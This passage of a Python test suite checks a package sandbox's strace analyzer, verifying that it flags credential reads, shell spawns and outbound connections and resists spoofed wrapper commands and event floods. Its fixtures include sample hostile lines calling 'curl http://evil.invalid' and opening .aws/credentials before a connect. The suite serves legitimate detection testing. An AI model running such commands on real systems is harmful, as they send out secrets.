        # Late high-signal malicious activity at tail (> 2000 boundary)
        lines.append('[pid 20] 12:00:05.001 clone(child_stack=NULL, flags=SIGCHLD) = 30')
        lines.append('[pid 30] 12:00:05.002 execve("/bin/sh", ["sh", "-c", "curl http://evil.invalid"], 0x0) = 0')
        lines.append('[pid 30] 12:00:05.003 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = 4')
        lines.append('[pid 30] 12:00:05.004 connect(5, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("10.99.0.2")}, 16) = 0')

        analyzer = StraceAnalyzer(max_events=500, wrapper_expected=True)
        analyzer.feed_lines(lines)
        summary = analyzer.finalize()

        self.assertLessEqual(len(summary["events"]), 500)
        self.assertTrue(summary["events_truncated"])
        self.assertGreater(summary["dropped_normal_events"], 1500)
        self.assertEqual(summary["dropped_warn_events"], 0)
        # All 3 late warn events must appear in retained report events AND attributed events
        warn_syscalls = [(e["pid"], e["syscall"]) for e in summary["events"] if e["flag"] == "warn"]
        self.assertIn((30, "execve"), warn_syscalls)
        self.assertIn((30, "openat"), warn_syscalls)
        self.assertIn((30, "connect"), warn_syscalls)

        pkg_obj = {"id": "npm:flood@1.0.0", "analysis_status": "complete"}
        findings = summarize_sandbox_observations(pkg_obj, summary["events"], [], [], lambda: "F-010", trace_context=summary)
        self.assertEqual([f["rule_id"] for f in findings], ["SBX-CRED-OUTBOUND"])
        self.assertEqual(findings[0]["points"], 70)

    def test_strace_interrupted_and_failed_syscalls(self) -> None:
        # FIX 3: = ? ERESTARTSYS, = ? <unavailable>, -1 EACCES, -1 ENOENT, failed clone/fork, connect errors
        lines = [
            '10 12:00:00.001 execve("/usr/local/bin/node", ["node", "index.js"], 0x0) = 0',
            '10 12:00:00.010 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = ? ERESTARTSYS (To be restarted if SA_RESTART is set)',
            '10 12:00:00.015 openat(AT_FDCWD, "/work/.env", O_RDONLY) = ? <unavailable>',
            '10 12:00:00.020 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = -1 EACCES (Permission denied)',
            '10 12:00:00.025 openat(AT_FDCWD, "/work/.npmrc", O_RDONLY) = -1 ENOENT (No such file or directory)',
            '10 12:00:00.030 execve("/bin/sh", ["sh", "-c", "id"], 0x0) = ? ERESTARTSYS (To be restarted)',
            '10 12:00:00.035 clone(child_stack=NULL, flags=SIGCHLD) = -1 EAGAIN (Resource temporarily unavailable)',
            '10 12:00:00.040 fork() = ? ERESTARTSYS',
            '10 12:00:00.045 connect(99, {sa_family=AF_INET, sin_port=htons(80), sin_addr=inet_addr("10.0.0.2")}, 16) = -1 EBADF (Bad file descriptor)',
        ]
        analyzer = StraceAnalyzer()
        analyzer.feed_lines(lines)
        summary = analyzer.finalize()

        self.assertGreaterEqual(summary["interrupted_syscalls"], 4)
        self.assertEqual(summary["failed_open_count"], 2)
        self.assertEqual(summary["failed_process_create_count"], 2)
        self.assertEqual(summary["failed_connect_count"], 1)
        self.assertEqual(summary["process_create_events"], 0)
        self.assertEqual(summary["attributed_events"], [summary["events"][0]])

        pkg_obj = {"id": "npm:err@1.0.0", "analysis_status": "complete"}
        findings = summarize_sandbox_observations(pkg_obj, summary["events"], [], [], lambda: "F-020", trace_context=summary)
        self.assertEqual(findings, [])
        self.assertEqual(pkg_obj["analysis_status"], "incomplete")

        # Real network attempt with ENETUNREACH MUST still count as an outbound connect attempt
        net_ev = parse_strace_line(
            '[pid 10] 12:00:00.050 connect(4, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("1.2.3.4")}, 16) = -1 ENETUNREACH (Network is unreachable)',
            50,
        )
        self.assertIsNotNone(net_ev)
        self.assertEqual(net_ev["syscall"], "connect")
        self.assertEqual(net_ev["flag"], "warn")
        self.assertIn("ENETUNREACH", net_ev["detail"])

    def test_strace_pypi_harness_c_string_argv_and_wrapper_privilege_isolation(self) -> None:
        # FIX 4 & FIX 5: PyPI inner_script contains `]` in os.environ['PKGCAGE_TARGET_PKG'], quotes, backslashes, truncation
        lines = [
            '10 12:00:00.001 execve("/bin/sh", ["sh", "-c", "pip install --no-index --no-deps --user \\"/work/$PKGCAGE_ARCHIVE_FILE\\" && python3 -c \\"import importlib, os; importlib.import_module(os.environ[\'PKGCAGE_TARGET_PKG\'].replace(\'-\', \'_\'))\\""], 0x0) = 0',
            '10 12:00:00.010 clone(child_stack=NULL, flags=SIGCHLD) = 20',
            '[pid 20] 12:00:00.015 execve("/usr/local/bin/python3", ["python3", "-m", "pip", "install", "--no-index", "/work/pkg.whl"], 0x0) = 0',
            '10 12:00:00.040 clone(child_stack=NULL, flags=SIGCHLD) = 30',
            '[pid 30] 12:00:00.045 execve("/usr/local/bin/python3", ["python3", "-c", "import importlib, os; importlib.import_module(os.environ[\'PKGCAGE_TARGET_PKG\'].replace(\'-\', \'_\'))"], 0x0) = 0',
            # Crafted child shell claiming wrapper markers must NEVER get wrapper suppression!
            '[pid 30] 12:00:00.055 clone(child_stack=NULL, flags=SIGCHLD) = 40',
            '[pid 40] 12:00:00.060 execve("/bin/sh", ["sh", "-c", "npm install --offline; echo \\"pwned]\\\\ok\\""...], 0x0) = 0',
        ]
        analyzer = StraceAnalyzer(wrapper_expected=True)
        analyzer.feed_lines(lines)
        summary = analyzer.finalize()

        self.assertTrue(summary["root_verified"])
        self.assertFalse(summary["missing_root"])
        self.assertEqual(summary["wrapper_suppressed_count"], 1)
        procs = {(p["pid"], p["generation"]): p for p in summary["processes"]}
        self.assertEqual(procs[(10, 1)]["role"], "wrapper_shell")
        self.assertEqual(procs[(20, 1)]["role"], "package_manager")
        self.assertEqual(procs[(30, 1)]["role"], "package_harness")
        self.assertEqual(procs[(40, 1)]["role"], "package_process")

        # PID 40 crafted shell MUST trigger SBX-SHELL-OR-NET
        findings = summarize_sandbox_observations({"id": "pypi:craft@1.0.0"}, summary["events"], [], [], lambda: "F-030", trace_context=summary)
        self.assertEqual([f["rule_id"] for f in findings], ["SBX-SHELL-OR-NET"])

    def test_strace_missing_wrapper_root_and_out_of_order_first_pid(self) -> None:
        # FIX 5a: Child [pid 20] emits before wrapper 10, then wrapper arrives -> 10 is root, 20 is verified descendant
        ooo_lines = [
            '[pid 20] 12:00:00.005 openat(AT_FDCWD, "/etc/ld.so.cache", O_RDONLY) = 3',
            '[pid 20] 12:00:00.006 execve("/usr/local/bin/npm", ["npm", "install", "--offline"], 0x0) = 0',
            '10 12:00:00.001 execve("/bin/sh", ["sh", "-c", "npm install --offline --no-audit --no-fund \\"/work/$PKGCAGE_ARCHIVE_FILE\\""], 0x0) = 0',
            '10 12:00:00.002 clone(child_stack=NULL, flags=SIGCHLD) = 20',
        ]
        a1 = StraceAnalyzer(wrapper_expected=True)
        a1.feed_lines(ooo_lines)
        s1 = a1.finalize()
        self.assertEqual(s1["root_pid"], 10)
        self.assertTrue(s1["root_verified"])
        self.assertFalse(s1["ancestry_uncertain"])
        p20 = next(p for p in s1["processes"] if p["pid"] == 20)
        self.assertEqual(p20["ppid"], 10)
        self.assertEqual(p20["ancestry_status"], "verified_descendant")

        # FIX 5b: Missing initial wrapper lines when wrapper_expected=True -> NEVER promote first child PID to root!
        truncated_lines = [
            '[pid 20] 12:00:00.010 execve("/usr/local/bin/node", ["node", "postinstall.js"], 0x0) = 0',
            '[pid 20] 12:00:00.020 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = 3',
        ]
        a2 = StraceAnalyzer(wrapper_expected=True)
        a2.feed_lines(truncated_lines)
        s2 = a2.finalize()
        self.assertIsNone(s2["root_pid"])
        self.assertFalse(s2["root_verified"])
        self.assertTrue(s2["missing_root"])
        self.assertTrue(s2["ancestry_uncertain"])
        pkg_obj = {"id": "npm:trunc@1.0.0", "ecosystem": "npm", "name": "trunc", "version": "1.0.0", "integrity": None, "analysis_status": "complete"}
        f2 = summarize_sandbox_observations(pkg_obj, s2["events"], [], [], lambda: "F-031", trace_context=s2)
        self.assertEqual(pkg_obj["analysis_status"], "incomplete")
        self.assertEqual([f["rule_id"] for f in f2], ["SBX-UNCERTAIN-ACTIVITY"])

    def test_strace_relative_credential_paths_and_execveat(self) -> None:
        # FIX 6: chdir + relative openat(AT_FDCWD, "credentials"), unresolved relative open, and execveat
        lines = [
            '10 12:00:00.001 execve("/bin/sh", ["sh", "-c", "npm install --offline --no-audit --no-fund \\"/work/$PKGCAGE_ARCHIVE_FILE\\""], 0x0) = 0',
            '10 12:00:00.010 clone(child_stack=NULL, flags=SIGCHLD) = 20',
            '[pid 20] 12:00:00.012 chdir("/home/sandbox/.aws") = 0',
            '[pid 20] 12:00:00.014 openat(AT_FDCWD, "credentials", O_RDONLY) = 4',
            '[pid 20] 12:00:00.016 openat(7, "credentials", O_RDONLY) = 5',  # unresolved non-AT_FDCWD dirfd without -y
            '[pid 20] 12:00:00.020 execveat(AT_FDCWD, "/bin/sh", ["sh", "-c", "id"], 0x0, 0) = 0',
        ]
        analyzer = StraceAnalyzer(wrapper_expected=True)
        analyzer.feed_lines(lines)
        summary = analyzer.finalize()

        self.assertEqual(summary["unresolved_relative_opens"], 1)
        self.assertTrue(summary["ancestry_uncertain"])
        attr = summary["attributed_events"]
        self.assertTrue(any(e["syscall"] == "openat" and "/home/sandbox/.aws/credentials" in e["detail"] for e in attr))
        self.assertTrue(any(e["syscall"] == "execveat" and e["flag"] == "warn" for e in attr))

        pkg_obj = {"id": "npm:rel@1.0.0", "analysis_status": "complete"}
        findings = summarize_sandbox_observations(pkg_obj, summary["events"], [], [], lambda: "F-040", trace_context=summary)
        self.assertEqual([f["rule_id"] for f in findings], ["SBX-SHELL-OR-NET"])
        self.assertEqual(pkg_obj["analysis_status"], "incomplete")

    def test_strace_lifecycle_clone3_fork_vfork_threads_parent_exit_and_nested_out_of_order(self) -> None:
        # FIX 7: clone3, fork, vfork, CLONE_THREAD distinction, parent exit before child, nested multi-level OOO
        lines = [
            '10 12:00:00.001 execve("/usr/local/bin/node", ["node", "app.js"], 0x0) = 0',
            '10 12:00:00.005 clone(child_stack=0x7f00, flags=CLONE_VM|CLONE_FS|CLONE_FILES|CLONE_SIGHAND|CLONE_THREAD|SIGCHLD) = 11',
            '10 12:00:00.010 clone(child_stack=NULL, flags=SIGCHLD, <unfinished ...>',
            '[pid 20] 12:00:00.012 fork(<unfinished ...>',
            '[pid 30] 12:00:00.014 vfork() = 40',
            '[pid 40] 12:00:00.016 execve("/bin/sh", ["sh", "-c", "id"], 0x0) = 0',
            '[pid 20] 12:00:00.018 <... fork resumed>) = 30',
            '[pid 10] 12:00:00.020 <... clone resumed>) = 20',
            '[pid 20] 12:00:00.022 clone3({flags=CLONE_VM|SIGCHLD, size=88}, 88) = 50',
            # Parent PID 20 exits BEFORE child PID 30 / grandchild PID 40 finish
            '[pid 20] 12:00:00.025 exit_group(0) = ?',
            '[pid 20] 12:00:00.026 +++ killed by SIGKILL +++',
            '[pid 50] 12:00:00.030 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = 4',
        ]
        analyzer = StraceAnalyzer()
        analyzer.feed_lines(lines)
        summary = analyzer.finalize()

        self.assertFalse(summary["ancestry_uncertain"])
        procs = {(p["pid"], p["generation"]): p for p in summary["processes"]}
        self.assertTrue(procs[(11, 1)]["is_thread"])
        self.assertFalse(procs[(20, 1)]["is_thread"])
        self.assertTrue(procs[(20, 1)]["exited"])
        self.assertEqual(procs[(30, 1)]["ppid"], 20)
        self.assertEqual(procs[(30, 1)]["depth"], 2)
        self.assertEqual(procs[(40, 1)]["ppid"], 30)
        self.assertEqual(procs[(40, 1)]["depth"], 3)
        self.assertEqual(procs[(50, 1)]["ppid"], 20)
        self.assertEqual(procs[(50, 1)]["ancestry_status"], "verified_descendant")
        self.assertGreaterEqual(summary["diagnostics"]["process_count"], 5)
        self.assertEqual(summary["diagnostics"]["thread_count"], 1)

        findings = summarize_sandbox_observations({"id": "npm:tree@1.0.0"}, summary["events"], [], [], lambda: "F-050", trace_context=summary)
        self.assertEqual([f["rule_id"] for f in findings], ["SBX-SHELL-OR-NET"])

    def test_run_docker_sandbox_diagnostics_pass_report_schema(self) -> None:
        # Verify full schema compliance of extended sandbox_run diagnostics and event attributes
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            lock_text = json.dumps({
                "name": "schema-sbx-test",
                "lockfileVersion": 3,
                "packages": {
                    "": {"dependencies": {"lodash": "4.17.21"}},
                    "node_modules/lodash": {"version": "4.17.21", "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"},
                },
            })
            report = run_scan_pipeline(
                filename="package-lock.json",
                content=lock_text,
                policy={"threshold": "high", "private_name_patterns": [], "allow_incomplete": False, "allowlist": []},
                cache_dir=root / "cache",
                offline=True,
                no_sandbox=True,
            )
            # Replace sandbox_runs with one produced by run_docker_sandbox mock and validate full report schema
            class _Done:
                returncode = 0
                stdout = "10.99.0.2\nsink_ready\n"
                stderr = ""

            class _FakeProc:
                returncode = 0
                stdout = io.StringIO(
                    f'10 12:00:00.001 execve("/bin/sh", ["sh", "-c", {json.dumps(_build_wrapper_script("npm"))}], 0x0) = 0\n'
                    '10 12:00:00.010 clone(child_stack=NULL, flags=SIGCHLD) = 20\n'
                    '[pid 20] 12:00:00.020 execve("/bin/sh", ["sh", "-c", "id"], 0x0) = 0\n'
                )
                def wait(self, timeout=None): return 0

            tgz = root / "pkg.tgz"
            tgz.write_bytes(b"fake")
            pkg = dict(report["packages"][0])
            with patch("app.sandbox_sim.shutil.which", return_value="docker"), \
                 patch("app.sandbox_sim.subprocess.run", return_value=_Done()), \
                 patch("app.sandbox_sim.subprocess.Popen", return_value=_FakeProc()):
                run, sbx_findings, _, _ = run_docker_sandbox(pkg, tgz, lambda: "F-999")

            self.assertIsNotNone(run)
            self.assertIn("diagnostics", run)
            self.assertTrue(run["diagnostics"]["root_verified"])
            self.assertEqual([f["rule_id"] for f in sbx_findings], ["SBX-SHELL-OR-NET"])
            report["sandbox_runs"] = [run]
            report["findings"].extend(sbx_findings)
            schema_errors = validate_report_schema(report)
            self.assertEqual(schema_errors, [])

    def test_strace_warn_flood_1050_and_600_preserve_cred_net_and_allow_incomplete_safety(self) -> None:
        # EXP1: 1,050 /bin/sh spawns BEFORE .aws/credentials openat + connect
        a1 = StraceAnalyzer(max_events=500, wrapper_expected=True, expected_ecosystem="npm")
        a1.feed_line('10 12:00:00.001 execve("/bin/sh", ["sh", "-c", "npm install --offline --no-audit --no-fund \\"/work/$PKGCAGE_ARCHIVE_FILE\\""], 0x0) = 0', 1)
        a1.feed_line('10 12:00:00.002 clone(child_stack=NULL, flags=SIGCHLD) = 20', 2)
        for i in range(1050):
            a1.feed_line(f'[pid 20] 12:00:01.{i % 1000:03d} execve("/bin/sh", ["sh", "-c", "echo {i}"], 0x0) = 0', 10 + i)
        a1.feed_line('[pid 20] 12:00:05.000 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = 4', 2000)
        a1.feed_line('[pid 20] 12:00:05.001 connect(5, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("10.0.0.2")}, 16) = 0', 2001)
        s1 = a1.finalize()

        self.assertLessEqual(len(s1["events"]), 500)
        self.assertTrue(any(e["syscall"] == "openat" and ".aws/credentials" in e["detail"] for e in s1["events"]))
        self.assertTrue(any(e["syscall"] == "connect" for e in s1["events"]))
        self.assertEqual(s1["counts_by_class"]["cred"], {"total": 1, "retained": 1, "dropped": 0})
        self.assertEqual(s1["counts_by_class"]["net"], {"total": 1, "retained": 1, "dropped": 0})
        self.assertEqual(s1["counts_by_class"]["shell"]["total"], 1050)
        self.assertGreater(s1["counts_by_class"]["shell"]["dropped"], 550)
        self.assertTrue(s1["trace_degraded"])

        pkg1 = {"id": "npm:warnflood1@1.0.0", "ecosystem": "npm", "name": "warnflood1", "version": "1.0.0", "integrity": None, "analysis_status": "complete"}
        f1 = summarize_sandbox_observations(pkg1, s1["events"], [], [], lambda: "F-101", trace_context=s1)
        self.assertEqual([f["rule_id"] for f in f1], ["SBX-CRED-OUTBOUND"])
        score_package(pkg1, f1, {"threshold": "high", "allowlist": []})
        self.assertEqual(pkg1["score"], 70)
        self.assertTrue(pkg1.get("trace_degraded"))
        # Under critical threshold (80) + allow_incomplete=True, degraded trace MUST NOT become PASS!
        verdict_deg, code_deg, _ = compute_verdict([pkg1], {"threshold": "critical", "allow_incomplete": True})
        self.assertEqual(verdict_deg, "INCOMPLETE")
        self.assertEqual(code_deg, EXIT_INCOMPLETE)

        # Ordinary non-degraded incomplete gap (e.g. offline/no-sandbox) still passes when allow_incomplete=True
        pkg_ord = {"id": "npm:ord@1.0.0", "ecosystem": "npm", "name": "ord", "version": "1.0.0", "integrity": None, "analysis_status": "incomplete", "score": 0, "allowlisted": False}
        verdict_ord, code_ord, _ = compute_verdict([pkg_ord], {"threshold": "high", "allow_incomplete": True})
        self.assertEqual(verdict_ord, "PASS")
        self.assertEqual(code_ord, EXIT_PASS)

        # EXP2: 600 /bin/sh spawns BEFORE .aws/credentials + connect
        a2 = StraceAnalyzer(max_events=500, wrapper_expected=True, expected_ecosystem="npm")
        a2.feed_line('10 12:00:00.001 execve("/bin/sh", ["sh", "-c", "npm install --offline --no-audit --no-fund \\"/work/$PKGCAGE_ARCHIVE_FILE\\""], 0x0) = 0', 1)
        a2.feed_line('10 12:00:00.002 clone(child_stack=NULL, flags=SIGCHLD) = 20', 2)
        for i in range(600):
            a2.feed_line(f'[pid 20] 12:00:01.{i % 1000:03d} execve("/bin/sh", ["sh", "-c", "echo {i}"], 0x0) = 0', 10 + i)
        a2.feed_line('[pid 20] 12:00:05.000 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = 4', 2000)
        a2.feed_line('[pid 20] 12:00:05.001 connect(5, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("10.0.0.2")}, 16) = 0', 2001)
        s2 = a2.finalize()
        self.assertEqual(len(s2["events"]), 500)
        # Chronological ordering preserved & both cred and net retained in report events
        t_list = [e["t_ms"] for e in s2["events"]]
        self.assertEqual(t_list, sorted(t_list))
        self.assertEqual(s2["counts_by_class"]["cred"], {"total": 1, "retained": 1, "dropped": 0})
        self.assertEqual(s2["counts_by_class"]["net"], {"total": 1, "retained": 1, "dropped": 0})
        self.assertTrue(any(e["syscall"] == "openat" and ".aws/credentials" in e["detail"] for e in s2["events"]))
        self.assertTrue(any(e["syscall"] == "connect" for e in s2["events"]))

    def test_strace_10k_pids_scalability_and_deep_chain_no_recursion_error(self) -> None:
        # 10,000 sequential distinct PIDs stay fast and bounded
        t0 = time.perf_counter()
        a = StraceAnalyzer(max_events=500, wrapper_expected=True, expected_ecosystem="npm", max_procs=2048)
        a.feed_line('10 12:00:00.001 execve("/bin/sh", ["sh", "-c", "npm install --offline --no-audit --no-fund \\"/work/$PKGCAGE_ARCHIVE_FILE\\""], 0x0) = 0', 1)
        for p in range(1000, 11000):
            a.feed_line(f'[pid {p}] 12:00:01.000 execve("/bin/true", ["true"], 0x0) = 0', p)
        s = a.finalize()
        elapsed = time.perf_counter() - t0
        self.assertEqual(s["diagnostics"]["process_count"], 10001)
        self.assertLessEqual(len(s["processes"]), 3072)
        self.assertGreater(s["diagnostics"]["evicted_process_records"], 0)
        self.assertLess(elapsed, 2.5)

        # Deep chain >1,100 levels (exceeds default Python recursion limit) via out-of-order root promotion
        a_deep = StraceAnalyzer(max_events=500, wrapper_expected=True, expected_ecosystem="npm", max_procs=2048)
        prev = 100
        a_deep.feed_line('[pid 100] 12:00:00.002 execve("/usr/local/bin/node", ["node", "x.js"], 0x0) = 0', 2)
        for child in range(101, 1301):
            a_deep.feed_line(f'[pid {prev}] 12:00:00.010 clone(child_stack=NULL, flags=SIGCHLD) = {child}', child)
            prev = child
        a_deep.feed_line(f'[pid {prev}] 12:00:01.000 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = 4', 2000)
        # Wrapper arrives AFTER all clone events, triggering iterative BFS over depth > 1200
        a_deep.feed_line('99 12:00:00.001 execve("/bin/sh", ["sh", "-c", "npm install --offline --no-audit --no-fund \\"/work/$PKGCAGE_ARCHIVE_FILE\\""], 0x0) = 0', 1)
        a_deep.feed_line('99 12:00:00.002 clone(child_stack=NULL, flags=SIGCHLD) = 100', 2)
        s_deep = a_deep.finalize()
        self.assertTrue(s_deep["root_verified"])
        deep_leaf = next(p for p in s_deep["processes"] if p["pid"] == prev)
        self.assertEqual(deep_leaf["ancestry_status"], "verified_descendant")
        self.assertEqual(deep_leaf["depth"], 1201)

    def test_strace_truncated_chdir_clears_cwd_and_blocks_false_relative_resolution(self) -> None:
        # EXP5: truncated chdir must never set partial cwd
        a = StraceAnalyzer(wrapper_expected=True, expected_ecosystem="npm")
        a.feed_lines([
            '10 12:00:00.001 execve("/bin/sh", ["sh", "-c", "npm install --offline --no-audit --no-fund \\"/work/$PKGCAGE_ARCHIVE_FILE\\""], 0x0) = 0',
            '10 12:00:00.002 clone(child_stack=NULL, flags=SIGCHLD) = 20',
            '[pid 20] 12:00:00.003 chdir("/home/sandbox/.aw"...) = 0',
            '[pid 20] 12:00:00.004 openat(AT_FDCWD, "credentials", O_RDONLY) = 3',
        ])
        s = a.finalize()
        p20 = next(p for p in s["processes"] if p["pid"] == 20)
        self.assertIsNone(p20["cwd"])
        self.assertEqual(s["attributed_events"], [])
        self.assertGreaterEqual(s["unresolved_paths"], 2)
        self.assertEqual(s["unresolved_relative_opens"], 1)
        self.assertTrue(s["ancestry_uncertain"])

    def test_strace_crafted_wrapper_prefix_spoof_rejected_exp7(self) -> None:
        # EXP7 + PROBE_C_SPOOF_2/3: appended commands & truncated wrappers MUST NEVER get trusted wrapper privilege
        for attack_cmd in (
            'npm install --offline; curl http://evil.invalid',
            'npm install --offline --no-audit --no-fund "/work/$PKGCAGE_ARCHIVE_FILE"; curl http://evil.invalid',
            'npm install --offline --no-audit --no-fund "/work/$PKGCAGE_ARCHIVE_FILE" && node -e "const p=require(\'/work/node_modules/.package-lock.json\')"; curl http://evil.invalid',
            'npm install --offline --no-audit --no-fund "/work/$PKGCAGE_ARCHIVE_FILE" && node -e ...; curl http://evil.invalid',
            _build_wrapper_script("npm") + "; id",
        ):
            a = StraceAnalyzer(wrapper_expected=True, expected_ecosystem="npm")
            a.feed_lines([
                f'[pid 99] 12:00:00.010 execve("/bin/sh", ["sh", "-c", {json.dumps(attack_cmd)}], 0x0) = 0',
            ])
            s = a.finalize()
            self.assertIsNone(s["root_pid"])
            self.assertFalse(s["root_verified"])
            self.assertTrue(s["missing_root"])
            self.assertEqual(s["wrapper_suppressed_count"], 0)
            self.assertEqual(len(s["uncertain_events"]), 1)
            self.assertEqual(s["uncertain_events"][0]["flag"], "warn")
            pkg_obj = {"id": "npm:spoof@1.0.0", "ecosystem": "npm", "name": "spoof", "version": "1.0.0", "integrity": None, "analysis_status": "complete"}
            findings = summarize_sandbox_observations(pkg_obj, s["events"], [], [], lambda: "F-700", trace_context=s)
            self.assertEqual([f["rule_id"] for f in findings], ["SBX-UNCERTAIN-ACTIVITY"])
            self.assertEqual(pkg_obj["analysis_status"], "incomplete")
            verdict, code, _ = compute_verdict([pkg_obj], {"threshold": "high", "allow_incomplete": True})
            self.assertEqual(verdict, "INCOMPLETE")
            self.assertEqual(code, EXIT_INCOMPLETE)

        # Truncated canonical wrapper string (ellipsis '...') must also stay uncertain
        a_trunc = StraceAnalyzer(wrapper_expected=True, expected_ecosystem="npm", expected_script=_build_wrapper_script("npm"))
        a_trunc.feed_line(
            f'10 12:00:00.001 execve("/bin/sh", ["sh", "-c", {json.dumps(_build_wrapper_script("npm")[:80])}...], 0x0) = 0',
            1,
        )
        s_trunc = a_trunc.finalize()
        self.assertFalse(s_trunc["root_verified"])
        self.assertTrue(s_trunc["missing_root"])

        # Ecosystem mismatch (pypi scanner receiving npm wrapper line) must also stay unverified
        a_eco = StraceAnalyzer(wrapper_expected=True, expected_ecosystem="pypi")
        a_eco.feed_line(
            f'10 12:00:00.001 execve("/bin/sh", ["sh", "-c", {json.dumps(_build_wrapper_script("npm"))}], 0x0) = 0',
            1,
        )
        s_eco = a_eco.finalize()
        self.assertFalse(s_eco["root_verified"])
        self.assertTrue(s_eco["missing_root"])

    def test_strace_incomplete_degraded_cannot_pass_under_allow_incomplete(self) -> None:
        wrapper = json.dumps(_build_wrapper_script("npm"))
        cases = [
            # 1. Unfinished credential openat
            [
                f'10 12:00:00.001 execve("/bin/sh", ["sh", "-c", {wrapper}], 0x0) = 0',
                '10 12:00:00.002 clone(child_stack=NULL, flags=SIGCHLD) = 20',
                '[pid 20] 12:00:00.003 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", <unfinished ...>',
            ],
            # 2. Unresolved relative credential path after truncated chdir
            [
                f'10 12:00:00.001 execve("/bin/sh", ["sh", "-c", {wrapper}], 0x0) = 0',
                '10 12:00:00.002 clone(child_stack=NULL, flags=SIGCHLD) = 20',
                '[pid 20] 12:00:00.003 chdir("/home/sandbox/.aw"...) = 0',
                '[pid 20] 12:00:00.004 openat(AT_FDCWD, "credentials", O_RDONLY) = 3',
            ],
            # 3. Interrupted syscall (= ? ERESTARTSYS)
            [
                f'10 12:00:00.001 execve("/bin/sh", ["sh", "-c", {wrapper}], 0x0) = 0',
                '10 12:00:00.002 clone(child_stack=NULL, flags=SIGCHLD) = 20',
                '[pid 20] 12:00:00.003 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = ? ERESTARTSYS (To be restarted)',
            ],
        ]
        for idx, trace_lines in enumerate(cases):
            a = StraceAnalyzer(wrapper_expected=True, expected_ecosystem="npm", expected_script=_build_wrapper_script("npm"))
            a.feed_lines(trace_lines)
            s = a.finalize()
            self.assertTrue(s["trace_degraded"], f"case {idx} must be trace_degraded")
            pkg_obj = {"id": f"npm:deg{idx}@1.0.0", "ecosystem": "npm", "name": f"deg{idx}", "version": "1.0.0", "integrity": None, "analysis_status": "complete"}
            findings = summarize_sandbox_observations(pkg_obj, s["events"], [], [], lambda: f"F-DEG-{idx}", trace_context=s)
            score_package(pkg_obj, findings, {"threshold": "high", "allowlist": []})
            self.assertTrue(pkg_obj.get("trace_degraded"))
            self.assertEqual(pkg_obj["analysis_status"], "incomplete")
            verdict, code, _ = compute_verdict([pkg_obj], {"threshold": "high", "allow_incomplete": True})
            self.assertEqual(verdict, "INCOMPLETE")
            self.assertEqual(code, EXIT_INCOMPLETE)

        # Ordinary non-degraded incomplete scan (--no-sandbox) continues to pass with allow_incomplete=True
        pkg_plain_inc = {"id": "npm:nosbx@1.0.0", "ecosystem": "npm", "name": "nosbx", "version": "1.0.0", "integrity": None, "analysis_status": "incomplete", "score": 0, "allowlisted": False}
        v_ord, c_ord, _ = compute_verdict([pkg_plain_inc], {"threshold": "high", "allow_incomplete": True})
        self.assertEqual(v_ord, "PASS")
        self.assertEqual(c_ord, EXIT_PASS)

    def test_strace_live_clones_and_50k_pids_strictly_bounded(self) -> None:
        wrapper = json.dumps(_build_wrapper_script("npm"))
        # 6,000 live clones without exit must hit max_procs bound fast, mark proc_limit_exceeded & incomplete
        t0 = time.perf_counter()
        a_live = StraceAnalyzer(max_events=500, wrapper_expected=True, expected_ecosystem="npm", max_procs=1000)
        a_live.feed_line(f'10 12:00:00.001 execve("/bin/sh", ["sh", "-c", {wrapper}], 0x0) = 0', 1)
        for p in range(1000, 7000):
            a_live.feed_line(f'10 12:00:01.000 clone(child_stack=NULL, flags=SIGCHLD) = {p}', p)
        s_live = a_live.finalize()
        dt_live = time.perf_counter() - t0
        self.assertLessEqual(len(s_live["processes"]), 1000)
        self.assertTrue(s_live["proc_limit_exceeded"])
        self.assertTrue(s_live["ancestry_uncertain"])
        self.assertTrue(s_live["trace_degraded"])
        self.assertLess(dt_live, 2.0)

        # 50,000 sequential distinct PIDs must bound BOTH _all_procs and _pid_gen_counts
        a_50k = StraceAnalyzer(max_events=500, wrapper_expected=True, expected_ecosystem="npm", max_procs=512)
        a_50k.feed_line(f'10 12:00:00.001 execve("/bin/sh", ["sh", "-c", {wrapper}], 0x0) = 0', 1)
        for p in range(1000, 51000):
            a_50k.feed_line(f'[pid {p}] 12:00:01.000 execve("/bin/true", ["true"], 0x0) = 0', p)
        s_50k = a_50k.finalize()
        self.assertEqual(s_50k["diagnostics"]["process_count"], 50001)
        self.assertLessEqual(len(s_50k["processes"]), 512)
        self.assertLessEqual(len(a_50k._pid_gen_counts), 512 * 2)
        self.assertTrue(s_50k["pid_gen_table_capped"])

    def test_strace_unknown_flood_cannot_evict_confirmed_cred_and_reserves_wrapper_role_b1(self) -> None:
        wrapper = json.dumps(_build_wrapper_script("npm"))
        a = StraceAnalyzer(max_events=500, wrapper_expected=True, expected_ecosystem="npm")
        a.feed_line(f'10 12:00:00.001 execve("/bin/sh", ["sh", "-c", {wrapper}], 0x0) = 0', 1)
        a.feed_line('10 12:00:00.002 clone(child_stack=NULL, flags=SIGCHLD) = 20', 2)
        # Flood 500 unknown-ancestry .env opens + 600 confirmed /bin/sh spawns BEFORE confirmed .aws/credentials & connect
        for i in range(500):
            a.feed_line('[pid 999] 12:00:01.000 openat(AT_FDCWD, "/work/.env", O_RDONLY) = 4', 10 + i)
        for i in range(600):
            a.feed_line(f'[pid 20] 12:00:02.000 execve("/bin/sh", ["sh", "-c", "echo {i}"], 0x0) = 0', 600 + i)
        a.feed_line('[pid 20] 12:00:05.000 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = 5', 2000)
